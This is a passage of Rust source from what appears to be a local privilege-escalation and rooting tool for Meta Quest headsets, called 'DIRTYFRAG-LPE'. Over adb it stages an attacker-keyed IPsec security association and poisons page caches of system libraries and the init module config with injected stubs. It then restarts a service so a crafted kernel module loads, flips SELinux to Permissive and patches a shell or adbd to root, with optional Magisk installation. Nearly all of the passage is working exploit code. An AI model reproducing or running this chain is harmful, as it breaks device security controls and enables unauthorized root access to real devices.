    let p = assets::write_to(workdir, "singularity_magisk.sh", assets::SINGULARITY_SH);
    adb.push(&p.to_string_lossy(), "/data/local/tmp/singularity_magisk.sh");
    let p = assets::write_to(workdir, "singularity-Magisk.apk", assets::SINGULARITY_APK);
    adb.push(&p.to_string_lossy(), "/data/local/tmp/singularity-Magisk.apk");
}

// ============================== merged flow (Quest Pro 4.19 / Q2 / Q3S .text-splice) ==============================
pub fn run_merged(t: &Target, device_override: Option<&str>, cleanup: Cleanup, _verify_root: bool, settle_ms: u64, skip_magisk: bool, local: bool, ksud: Option<&str>) {
    let workdir = make_workdir(local);
    banner(&format!("DIRTYFRAG-LPE (merged)   target: {}{}", t.s(&["name"]), if local { "  (on-device / --local)" } else { "" }));
    info(&t.s(&["description"]));
    let (serial, adb) = if local { ("local".to_string(), Adb::new_local()) }
                        else { let s = pick_device(&t.s(&["device", "build_incremental"]), device_override); (s.clone(), Adb::new(&s)) };
    step("Preflight");
    let dev_build = adb.getprop("ro.build.version.incremental");
    let m = format!("device {}  build {}", serial, dev_build);
    if dev_build == t.s(&["device", "build_incremental"]) { ok(&m); } else { warn(&m); }
    let before = adb.sh("getenforce");
    info(&format!("uid={}  getenforce={}  (merged chain: {} carrier, enforcing@+{}, cred@{})",
        adb.sh("id -u"), before, mod_name(&t.s(&["carrier", "device_path"])), t.hx_or(&["kernel", "enforcing_off"], 0), t.s_opt(&["kernel", "cred_off"]).unwrap_or("0x778".into())));
    if before != "Enforcing" { warn(&format!("SELinux already {} (chain assumes Enforcing; will still run)", before)); }
    let dex = assets::write_to(&workdir, "e2e.dex", assets::E2E_DEX);
    adb.push(&dex.to_string_lossy(), "/data/local/tmp/e2e.dex"); ok("pushed e2e.dex");
    disable_phantom(&adb);

    // Old builds (e.g. Q2 4.19.157) have no daemon-mapped lib with a big-enough exec gap for the full
    // merged cred stub. If the merged inject stub won't fit (or split_flow is set), take the split path:
    // a small enforcing-only ctor -> Permissive, then a shell-direct renamed cred carrier -> root.
    let adb_root_early = cleanup == Cleanup::AdbRoot;
    if t.bool_or(&["split_flow"], false) || !merged_stub_fits(t, adb_root_early) {
        return run_merged_split(t, &serial, &adb, cleanup, settle_ms, skip_magisk, local, &workdir, ksud);
    }

    banner("STAGE  (shell: Dirty-Frag SA)");
    let mut stager = Stager::new(&serial, local);
    step(&format!("Staging attacker-keyed AES-GCM ESP SA ({})", t.s(&["dirtyfrag", "sa_spi"])));
    let port = stager.start().unwrap_or_else(|| { die("stager failed (stale SA? reboot to clear xfrm)") });
    ok(&format!("SA live, encap port {}", port));

    let ik = t.inj_key();
    let adb_root = cleanup == Cleanup::AdbRoot;
    let mut wsh: Option<WaitShell> = None;
    let eva_stub_len;
    let mut reverted = false;

    // target pid (adbd for adb-root, else waiting shell)
    let pid: i64;
    if adb_root {
        let p = adbd_pid(&adb).unwrap_or_else(|| { stager.stop(); die("could not find adbd pid") });
        step(&format!("Target: adbd pid {} (cred-patch -> uid0 + all caps + kernel context)", p));
        pid = p.parse().unwrap_or(0);
    } else {
        step("Launching waiting shell (pid baked into carrier, cred-patched to uid 0 at module load)");
        let cmod = mod_name(&t.s(&["carrier", "device_path"]));
        let mut w = WaitShell::new(&serial, local, skip_magisk, &cmod, ksud);
        let p = w.start().unwrap_or_else(|| { stager.stop(); die("waiting shell failed") });
        ok(&format!("waiting shell pid {}", p));
        pid = p;
        wsh = Some(w);
    }

    banner("BUILD  (host)");
    step(&format!("Merged carrier (build_credmod: enforcing=0 + status-sync + cred-patch{}, anchor-relative)", if adb_root { " + kernel-context" } else { "" }));
    let cc = read_local(&t.local_path(&["carrier", "local_ko"]));
    let (credko, cmsg) = build_cred(t, cc.clone(), pid, adb_root);
    ok(&cmsg);
    let carrier_want = credko.clone();
    let carrier_cur = cc;
    step("init.insmod.cfg  (+insmod line for the carrier)");
    let cfg_orig = read_local(&t.local_path(&["cfg", "local_cfg"]));
    let modprobe_kill_m = t.hx_opt(&["cfg", "modprobe_kill_off"]).map(|v| v as usize);
    let (cfg_cur, cfg_want) = build_cfg(cfg_orig, &t.s(&["carrier", "device_path"]), t.hx(&["cfg", "inject_off"]) as usize, t.hx(&["cfg", "inject_len"]) as usize, modprobe_kill_m).unwrap_or_else(|e| die(&e));
    ok(&format!("cfg patched  ({} diff bytes)", cfg_want.iter().zip(&cfg_cur).filter(|(a, b)| a != b).count()));

    banner("POISON  (shell -> page caches)");
    let shell_cfg = t.bool_or(&["cfg", "shell_poison_under_enforcing"], false);
    let mut inj_files = vec![(t.s(&["carrier", "device_path"]), carrier_cur, carrier_want)];
    if !shell_cfg { inj_files.push((t.s(&["cfg", "device_path"]), cfg_cur.clone(), cfg_want.clone())); }
    step(&format!("inject-lib stub  (init_array[0] -> {}-file poison in the gap)", inj_files.len()));
    let spi = t.hx(&["dirtyfrag", "sa_spi"]) as u32;
    let kmb = t.hx(&["dirtyfrag", "keymat_base"]) as u8;
    let (eva_raw, eva_spec, cnts) = build_inject_stub(spi, kmb, port,
        t.hx(&[ik, "stub_gap_off"]) as u64, t.hx(&[ik, "stub_gap_size"]) as usize,
        t.hx(&[ik, "orig_ctor_off"]) as u64, t.hx(&[ik, "init_array_off"]) as u64, &inj_files,
        t.bool_or(&["carrier", "hold_loop"], false)).unwrap_or_else(|e| die(&e));
    eva_stub_len = eva_raw.len();
    info(&format!("stub {}B  (IVs={:?})  gap fits {}B", eva_raw.len(), cnts, t.hx(&[ik, "stub_gap_size"])));
    poison(&adb, &workdir, &inj_dev_path(t), &eva_spec, "inject");
    step("libandroid_servers::dump stub  (-> ctl.restart trackingservice)");
    let ctl_svc = t.s_opt(&["services", "tracking_init"]).unwrap_or_else(|| t.s(&["services", "tracking"]));
    let (las_raw, las_spec) = build_libas_stub(&t.s(&["property_socket"]), &ctl_svc,
        t.hx(&["libandroid_servers", "dump_off"]) as u64, t.hx(&["libandroid_servers", "dump_size"]) as usize).unwrap_or_else(|e| die(&e));
    let orig_las = adb.read_region(&t.s(&["libandroid_servers", "device_path"]), t.hx(&["libandroid_servers", "dump_off"]) as u64, las_raw.len());
    poison(&adb, &workdir, &t.s(&["libandroid_servers", "device_path"]), &las_spec, "libas");

    let do_revert = |adb: &Adb, workdir: &Path, reverted: &mut bool| {
        if *reverted { return; }
        *reverted = true;
        if eva_stub_len > 0 {
            poison(adb, workdir, &inj_dev_path(t), &inject_restore_spec(t.hx(&[ik, "stub_gap_off"]) as u64, t.hx(&[ik, "init_array_off"]) as u64, t.hx(&[ik, "orig_ctor_off"]) as u64, eva_stub_len), "inject_restore");
        }
        if !orig_las.is_empty() {
            poison(adb, workdir, &t.s(&["libandroid_servers", "device_path"]), &libas_restore_spec(t.hx(&["libandroid_servers", "dump_off"]) as u64, &orig_las), "libas_restore");
        }
    };

    banner("TRIGGER  (shell)");
    let tsvc = t.s(&["services", "tracking"]);
    let isvc = t.s(&["services", "insmod_sh"]);
    step(&format!("dumpsys input  ->  system_server restarts {}  ->  ctor poisons carrier", tsvc));
    let pid0 = adb.sh(&format!("pidof {}", tsvc));
    {
        let las_p = t.s(&["libandroid_servers", "device_path"]);
        let las_pg = t.hx(&["libandroid_servers", "dump_off"]) / 4096;
        let inj_p = inj_dev_path(t);
        let inj_pg = t.hx(&[ik, "stub_gap_off"]) / 4096;
        let inj_ia_pg = t.hx(&[ik, "init_array_off"]) / 4096;
        let extra_dd = if inj_ia_pg != inj_pg {
            format!("dd if={inj} bs=4096 skip={iip} count=1 of=/dev/null 2>/dev/null;", inj=inj_p, iip=inj_ia_pg)
        } else { String::new() };
        adb.sh(&format!(
            "(for i in $(seq 1 25);do dd if={las} bs=4096 skip={lp} count=1 of=/dev/null 2>/dev/null;\
             dd if={inj} bs=4096 skip={ip} count=1 of=/dev/null 2>/dev/null;{extra}sleep 0.2;done)& \
             H=$!;dumpsys input >/dev/null 2>&1;kill $H 2>/dev/null;wait $H 2>/dev/null",
            las=las_p, lp=las_pg, inj=inj_p, ip=inj_pg, extra=extra_dd));
    }
    let mut pid1 = pid0.clone();
    for _ in 0..200 { ms(100); pid1 = adb.sh(&format!("pidof {}", tsvc)); if !pid1.is_empty() && pid1 != pid0 { break; } }
    if pid1 == pid0 || pid1.is_empty() {
        err(&format!("{} did not restart (pid still {}) — dump stub not hit", tsvc, pid0));
        do_revert(&adb, &workdir, &mut reverted); stager.stop();
        if let Some(mut w) = wsh { w.stop(); }
        return;
    }
    ok(&format!("{} restarted  pid {} -> {}", tsvc, pid0, pid1));
    info(&format!("settling {}ms for the ctor's carrier poison to complete", settle_ms));
    ms(settle_ms);

    step("Reverting inject-lib + libandroid poison (ctor done; before module load)");
    do_revert(&adb, &workdir, &mut reverted);

    if shell_cfg {
        step("init.insmod.cfg  (shell-direct; readable under Enforcing here)");
        adb.sh(&format!("cat {} >/dev/null 2>&1", t.s(&["cfg", "device_path"])));
        let off = t.hx(&["cfg", "inject_off"]) as usize; let ln = t.hx(&["cfg", "inject_len"]) as usize;
        let mut spec = Vec::new();
        for i in off..off + ln { spec.extend_from_slice(&(i as u32).to_le_bytes()); spec.push(cfg_want[i]); }
        poison(&adb, &workdir, &t.s(&["cfg", "device_path"]), &spec, "cfg");
    } else {
        info("init.insmod.cfg was poisoned by the 2-file ctor (not shell-readable under Enforcing)");
    }

    step(&format!("setprop ctl.start {}  ->  init finit_modules the poisoned carrier", isvc));
    adb.sh(&format!("setprop ctl.start {}", isvc));

    banner("VERIFY  (enforcing flip + root)");
    let mut rooted = false;
    let mut uline = String::new();
    for _ in 0..100 {
        ms(200);
        if adb_root { if adb.sh("id -u") == "0" { rooted = true; break; } }
        else if let Some(w) = &wsh { uline = adb.sh(&format!("grep -m1 Uid /proc/{}/status 2>/dev/null", w.pid.unwrap_or(0))); if uline.split_whitespace().nth(1) == Some("0") { rooted = true; break; } }
    }
    let after = adb.sh("getenforce");
    let mut success = false;
    if after == "Permissive" {
        win(&format!("SELinux {} -> {}   (zero root)", before, after));
        if rooted {
            if adb_root { win(&format!("adbd (pid {}) cred-patched -> NEW adb shells are uid 0 + kernel ctx", pid)); }
            else { win(&format!("waiting shell {} cred-patched -> uid 0", wsh.as_ref().and_then(|w| w.pid).unwrap_or(0))); }
            success = true;
        } else {
            err(&format!("permissive but {}", if adb_root { "adb shell not root yet".to_string() } else { format!("shell not cred-patched — {}", if uline.is_empty() { "no Uid line".into() } else { uline }) }));
        }
    } else {
        err(&format!("getenforce={} (expected Permissive) — carrier load failed / did not run", after));
    }

    do_revert(&adb, &workdir, &mut reverted);
    stager.stop(); ok("stager stopped (SA reaped)");

    if !success {
        if let Some(mut w) = wsh { w.stop(); }
        err("merged chain did NOT complete — inject/libandroid poisons reverted.");
        warn("if the DEVICE crashed/rebooted after this, grab the panic log once it is back:");
        warn("  su -c 'cat /sys/fs/pstore/console-ramoops-0 /sys/fs/pstore/dmesg-ramoops-0 /proc/last_kmsg 2>/dev/null'");
        return;
    }

    match cleanup {
        Cleanup::Postex => {
            let mut w = wsh.take().unwrap();
            banner("POST-EX  (root shell -> Magisk)");
            stage_postex_assets(&adb, &workdir);
            step("Releasing rooted shell -> postex.sh (drop_caches, rmmod, Magisk, setenforce 1)");
            w.release();
            for _ in 0..90 { if adb.sh("[ -f /data/local/tmp/postex_done ] && echo y") == "y" { break; } secs(2); }
            w.stop();
            banner("POST-EX RESULT");
            let logtxt = adb.sh("cat /data/local/tmp/postex.log 2>/dev/null");
            println!("{}", if logtxt.is_empty() { "(no log)".into() } else { logtxt });
            let ge = adb.sh("getenforce");
            if ge == "Enforcing" { win(&format!("final getenforce={}  (Magisk policy live if Enforcing)", ge)); } else { warn(&format!("final getenforce={}", ge)); }
        }
        Cleanup::Ksud => run_ksud(&adb, &mut wsh.take().unwrap()),
        Cleanup::AdbRoot => {
            banner("DONE  (adbd rooted + Permissive, NO Magisk)");
            win("adbd is uid0 + all caps + kernel context; SELinux left Permissive.");
            info("Open a NEW adb shell to get full root:   adb shell   ->   id  (uid=0)");
            warn("residue (needs reboot): carrier page-cache poison + loaded carrier module (exit neutralized, rmmod-safe)");
        }
        _ => {
            banner("DONE  (rooted + Permissive, code poisons reverted)");
            if let Some(mut w) = wsh { w.stop(); }
            info("device is Permissive with a root-capable module loaded; run again with --postex/--adb-root.");
            warn("residue (needs reboot): carrier/cfg page-cache poison + loaded carrier module");
        }
    }
}

/// Would the full merged cred inject-stub fit the inject-lib's exec gap? (size only; pid irrelevant)
fn merged_stub_fits(t: &Target, adb_root: bool) -> bool {
    let cc = match std::fs::read(t.local_path(&["carrier", "local_ko"])) { Ok(b) => b, Err(_) => return true };
    let (dsel, dfv, dpt, dssuse) = deltas(t);
    let enf = t.hx_or(&["kernel", "enforcing_off"], 0) as u32;
    let cred = t.hx_or(&["kernel", "cred_off"], 0x778) as u32;
    let csec = if adb_root { t.hx_opt(&["kernel", "cred_security_off"]).map(|v| v as u32) } else { None };
    let (credko, _) = match build_credmod(cc.clone(), dsel, dfv, dpt, 0, dssuse, enf, cred, csec) { Ok(x) => x, Err(_) => return true };
    let shell_cfg = t.bool_or(&["cfg", "shell_poison_under_enforcing"], false);
    let cfg_orig = match std::fs::read(t.local_path(&["cfg", "local_cfg"])) { Ok(b) => b, Err(_) => return true };
    let (cfg_cur, cfg_want) = match build_cfg(cfg_orig, &t.s(&["carrier", "device_path"]), t.hx(&["cfg", "inject_off"]) as usize, t.hx(&["cfg", "inject_len"]) as usize, t.hx_opt(&["cfg", "modprobe_kill_off"]).map(|v| v as usize)) { Ok(x) => x, Err(_) => return true };
    let ik = t.inj_key();
    let mut files = vec![(t.s(&["carrier", "device_path"]), cc, credko)];
    if !shell_cfg { files.push((t.s(&["cfg", "device_path"]), cfg_cur, cfg_want)); }
    build_inject_stub(t.hx(&["dirtyfrag", "sa_spi"]) as u32, t.hx(&["dirtyfrag", "keymat_base"]) as u8, 9999,
        t.hx(&[ik, "stub_gap_off"]) as u64, t.hx(&[ik, "stub_gap_size"]) as usize,
        t.hx(&[ik, "orig_ctor_off"]) as u64, t.hx(&[ik, "init_array_off"]) as u64, &files,
        t.bool_or(&["carrier", "hold_loop"], false)).is_ok()
}

const SPLIT_CRED_MOD: &str = "rdbgcp";   // Phase-B module name (distinct from the loaded Phase-A carrier)

// ============================== split merged flow (old builds: small ctor gap) ==============================
// Phase A: inject a SMALL enforcing-only carrier via the tracking-daemon ctor -> Permissive.
// Phase B: under Permissive/DAC, load a renamed FULL cred carrier via a shell-poisoned cfg -> root.
// e2e.dex is already pushed and phantom disabled by the caller (run_merged).
fn run_merged_split(t: &Target, serial: &str, adb: &Adb, cleanup: Cleanup, settle_ms: u64, skip_magisk: bool, local: bool, workdir: &Path, ksud: Option<&str>) {
    banner("SPLIT MERGED FLOW  (small enforcing ctor -> Permissive; then shell-direct cred carrier -> root)");
    let adb_root = cleanup == Cleanup::AdbRoot;
    let before = adb.sh("getenforce");
    let ik = t.inj_key();
    let (dsel, dfv, dpt, dssuse) = deltas(t);
    let enf = t.hx_or(&["kernel", "enforcing_off"], 0) as u32;
    let cred = t.hx_or(&["kernel", "cred_off"], 0x778) as u32;
    let spi = t.hx(&["dirtyfrag", "sa_spi"]) as u32;
    let kmb = t.hx(&["dirtyfrag", "keymat_base"]) as u8;
    let shell_cfg = t.bool_or(&["cfg", "shell_poison_under_enforcing"], false);
    let cc = read_local(&t.local_path(&["carrier", "local_ko"]));

    banner("STAGE  (shell: Dirty-Frag SA)");
    let mut stager = Stager::new(serial, local);
    step(&format!("Staging attacker-keyed AES-GCM ESP SA ({})", t.s(&["dirtyfrag", "sa_spi"])));
    let port = stager.start().unwrap_or_else(|| die("stager failed (stale SA? reboot to clear xfrm)"));
    ok(&format!("SA live, encap port {}", port));

    // ---------------- Phase A: enforcing-only carrier -> Permissive ----------------
    banner("PHASE A  (enforcing-only carrier via ctor)");
    step("Building enforcing-only carrier (build_credmod enforcing_only: enforcing=0 + status-sync)");
    let (enfko, emsg) = build_credmod_ex(cc.clone(), dsel, dfv, dpt, 0, dssuse, enf, cred, None, true)
        .unwrap_or_else(|e| { stager.stop(); die(&format!("build_credmod_ex: {}", e)) });
    ok(&emsg);
    let cfg_orig = read_local(&t.local_path(&["cfg", "local_cfg"]));
    let (cfg_cur, cfg_want) = build_cfg(cfg_orig, &t.s(&["carrier", "device_path"]),
        t.hx(&["cfg", "inject_off"]) as usize, t.hx(&["cfg", "inject_len"]) as usize,
        t.hx_opt(&["cfg", "modprobe_kill_off"]).map(|v| v as usize)).unwrap_or_else(|e| die(&e));

    let mut inj_files = vec![(t.s(&["carrier", "device_path"]), cc.clone(), enfko)];
    if !shell_cfg { inj_files.push((t.s(&["cfg", "device_path"]), cfg_cur.clone(), cfg_want.clone())); }
    step(&format!("inject-lib stub  (init_array[0] -> {}-file enforcing poison in the gap)", inj_files.len()));
    let (eva_raw, eva_spec, cnts) = build_inject_stub(spi, kmb, port,
        t.hx(&[ik, "stub_gap_off"]) as u64, t.hx(&[ik, "stub_gap_size"]) as usize,
        t.hx(&[ik, "orig_ctor_off"]) as u64, t.hx(&[ik, "init_array_off"]) as u64, &inj_files,
        t.bool_or(&["carrier", "hold_loop"], false))
        .unwrap_or_else(|e| { stager.stop(); die(&format!("Phase-A inject stub: {}", e)) });
    let eva_stub_len = eva_raw.len();
    info(&format!("stub {}B (IVs={:?}) gap fits {}B", eva_raw.len(), cnts, t.hx(&[ik, "stub_gap_size"])));
    poison(adb, workdir, &inj_dev_path(t), &eva_spec, "inject");
    step(&format!("libandroid_servers::dump stub  (-> ctl.restart {})", t.s(&["services", "tracking"])));
    let (las_raw, las_spec) = build_libas_stub(&t.s(&["property_socket"]), &t.s(&["services", "tracking"]),
        t.hx(&["libandroid_servers", "dump_off"]) as u64, t.hx(&["libandroid_servers", "dump_size"]) as usize).unwrap_or_else(|e| die(&e));
    let orig_las = adb.read_region(&t.s(&["libandroid_servers", "device_path"]), t.hx(&["libandroid_servers", "dump_off"]) as u64, las_raw.len());
    poison(adb, workdir, &t.s(&["libandroid_servers", "device_path"]), &las_spec, "libas");

    let mut reverted = false;
    let do_revert = |adb: &Adb, workdir: &Path, reverted: &mut bool| {
        if *reverted { return; } *reverted = true;
        poison(adb, workdir, &inj_dev_path(t), &inject_restore_spec(t.hx(&[ik, "stub_gap_off"]) as u64, t.hx(&[ik, "init_array_off"]) as u64, t.hx(&[ik, "orig_ctor_off"]) as u64, eva_stub_len), "inject_restore");
        if !orig_las.is_empty() {
            poison(adb, workdir, &t.s(&["libandroid_servers", "device_path"]), &libas_restore_spec(t.hx(&["libandroid_servers", "dump_off"]) as u64, &orig_las), "libas_restore");
        }
    };

    banner("TRIGGER  (shell)");
    let tsvc = t.s(&["services", "tracking"]);
    let isvc = t.s(&["services", "insmod_sh"]);
    step(&format!("dumpsys input  ->  system_server restarts {}  ->  ctor poisons carrier", tsvc));
    let pid0 = adb.sh(&format!("pidof {}", tsvc));
    {
        let las_p = t.s(&["libandroid_servers", "device_path"]);
        let las_pg = t.hx(&["libandroid_servers", "dump_off"]) / 4096;
        let inj_p = inj_dev_path(t);
        let inj_pg = t.hx(&[ik, "stub_gap_off"]) / 4096;
        let inj_ia_pg = t.hx(&[ik, "init_array_off"]) / 4096;
        let extra_dd = if inj_ia_pg != inj_pg {
            format!("dd if={inj} bs=4096 skip={iip} count=1 of=/dev/null 2>/dev/null;", inj=inj_p, iip=inj_ia_pg)
        } else { String::new() };
        adb.sh(&format!(
            "(for i in $(seq 1 25);do dd if={las} bs=4096 skip={lp} count=1 of=/dev/null 2>/dev/null;\
             dd if={inj} bs=4096 skip={ip} count=1 of=/dev/null 2>/dev/null;{extra}sleep 0.2;done)& \
             H=$!;dumpsys input >/dev/null 2>&1;kill $H 2>/dev/null;wait $H 2>/dev/null",
            las=las_p, lp=las_pg, inj=inj_p, ip=inj_pg, extra=extra_dd));
    }
    let mut pid1 = pid0.clone();
    for _ in 0..200 { ms(100); pid1 = adb.sh(&format!("pidof {}", tsvc)); if !pid1.is_empty() && pid1 != pid0 { break; } }
    if pid1 == pid0 || pid1.is_empty() {
        err(&format!("{} did not restart (pid still {}) — dump stub not hit", tsvc, pid0));
        do_revert(adb, workdir, &mut reverted); stager.stop(); return;
    }
    ok(&format!("{} restarted  pid {} -> {}", tsvc, pid0, pid1));
    info(&format!("settling {}ms for the ctor's carrier poison to complete", settle_ms));
    ms(settle_ms);
    step("Reverting inject-lib + libandroid poison (ctor done; before module load)");
    do_revert(adb, workdir, &mut reverted);

    if shell_cfg {
        step("init.insmod.cfg  (shell-direct: insmod the enforcing carrier)");
        adb.sh(&format!("cat {} >/dev/null 2>&1", t.s(&["cfg", "device_path"])));
        poison(adb, workdir, &t.s(&["cfg", "device_path"]), &cfg_pe_spec(t, &t.s(&["carrier", "device_path"])), "cfg");
    } else {
        info("init.insmod.cfg was poisoned by the 2-file ctor");
    }
    step(&format!("setprop ctl.start {}  ->  init finit_modules the enforcing carrier", isvc));
    adb.sh(&format!("setprop ctl.start {}", isvc));

    banner("VERIFY  (enforcing flip)");
    let mut after = String::new();
    for _ in 0..100 { ms(100); after = adb.sh("getenforce"); if after == "Permissive" { break; } }
    if after != "Permissive" {
        err(&format!("getenforce={} (expected Permissive) — Phase-A carrier load failed", after));
        stager.stop();
        warn("if the DEVICE crashed, grab the panic log once it is back:");
        warn("  su -c 'cat /sys/fs/pstore/console-ramoops-0 /sys/fs/pstore/dmesg-ramoops-0 2>/dev/null'");
        return;
    }
    win(&format!("SELinux {} -> {}   (zero root)", before, after));
    stager.stop(); ok("stager stopped (SA reaped) — Phase B is shell-direct under DAC");

    // ---------------- Phase B: renamed cred carrier via shell-poisoned cfg -> root ----------------
    banner("PHASE B  (cred carrier via shell, under Permissive)");
    let pid: i64;
    let mut wsh: Option<WaitShell> = None;
    if adb_root {
        let p = adbd_pid(adb).unwrap_or_else(|| die("could not find adbd pid"));
        step(&format!("Target: adbd pid {} (cred-patch -> uid0 + all caps + kernel context)", p));
        pid = p.parse().unwrap_or(0);
    } else {
        step("Launching waiting shell (to be cred-patched to uid 0)");
        let mut w = WaitShell::new(serial, local, skip_magisk, &format!("{} {}", mod_name(&t.s(&["carrier", "device_path"])), SPLIT_CRED_MOD), ksud);
        let p = w.start().unwrap_or_else(|| die("waiting shell failed"));
        ok(&format!("waiting shell pid {}", p));
        pid = p; wsh = Some(w);
    }
    step(&format!("Building FULL cred carrier (rename module -> '{}', coexists with loaded carrier)", SPLIT_CRED_MOD));
    let (credko, cmsg) = build_cred(t, cc.clone(), pid, adb_root);
    info(&cmsg);
    let credko = rename_module(credko, SPLIT_CRED_MOD).unwrap_or_else(|e| die(&format!("rename_module: {}", e)));
    push_bytes(adb, workdir, "uv.ko", &credko, "/data/local/tmp/uv.ko");
    if cleanup == Cleanup::Postex { stage_postex_assets(adb, workdir); }
    step("Poisoning init.insmod.cfg -> insmod uv.ko (shell, permissive)");
    poison_cfg_direct(t, adb, workdir, "/data/local/tmp/uv.ko");
    step(&format!("setprop ctl.start {} -> loads uv.ko -> cred-patch", isvc));
    adb.sh(&format!("setprop ctl.start {}", isvc));

    let mut rooted = false; let mut uline = String::new();
    for _ in 0..30 {
        secs(1);
        if adb_root { let ul = adb.sh(&format!("grep -m1 Uid /proc/{}/status 2>/dev/null", pid)); if ul.split_whitespace().nth(1) == Some("0") { rooted = true; break; } }
        else if let Some(w) = &wsh { uline = adb.sh(&format!("grep -m1 Uid /proc/{}/status 2>/dev/null", w.pid.unwrap_or(0))); if uline.split_whitespace().nth(1) == Some("0") { rooted = true; break; } }
    }
    if !rooted {
        if let Some(mut w) = wsh { w.stop(); }
        die(&format!("cred carrier load did not root the target (uv.ko failed?) — {}", if uline.is_empty() { "no Uid line".into() } else { uline }));
    }

    banner("RESULT");
    if adb_root {
        win(&format!("adbd (pid {}) cred-patched -> NEW adb shells are uid 0 + all caps + kernel context", pid));
        info("Open a NEW adb shell to get full root:   adb shell   ->   id  (uid=0)");
        warn("residue (needs reboot): carrier page-cache poison + 2 loaded modules (rdbg + rdbgcp, exit neutralized)");
        return;
    }
    win(&format!("waiting shell {} cred-patched -> uid 0", pid));
    match cleanup {
        Cleanup::Postex => {
            let mut w = wsh.take().unwrap();
            banner("POST-EX  (root shell -> Magisk)");
            step("Releasing rooted shell -> postex.sh (drop_caches, rmmod, Magisk, setenforce 1)");
            w.release();
            for _ in 0..90 { if adb.sh("[ -f /data/local/tmp/postex_done ] && echo y") == "y" { break; } secs(2); }
            w.stop();
            banner("POST-EX RESULT");
            let logtxt = adb.sh("cat /data/local/tmp/postex.log 2>/dev/null");
            println!("{}", if logtxt.is_empty() { "(no log)".into() } else { logtxt });
            let ge = adb.sh("getenforce");
            if ge == "Enforcing" { win(&format!("final getenforce={}  (Magisk policy live if Enforcing)", ge)); } else { warn(&format!("final getenforce={}", ge)); }
        }
        Cleanup::Ksud => run_ksud(adb, &mut wsh.take().unwrap()),
        _ => {
            if let Some(mut w) = wsh { w.stop(); }
            info("device is Permissive with a root-capable module loaded; run again with --postex/--adb-root.");
            warn("residue (needs reboot): carrier/cfg page-cache poison + 2 loaded modules (rdbg + rdbgcp)");
        }
    }
}

fn make_workdir(local: bool) -> PathBuf {
    // on-device (--local) the host temp_dir (/tmp) may be unwritable; stage under /data/local/tmp.
    let mut d = if local { PathBuf::from("/data/local/tmp") } else { std::env::temp_dir() };
    let pid = std::process::id();
    let nanos = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|x| x.subsec_nanos()).unwrap_or(0);
    d.push(format!("fuguquest_{}_{}", pid, nanos));
    std::fs::create_dir_all(&d).unwrap_or_else(|e| die(&format!("mkdir workdir: {}", e)));
    d
}
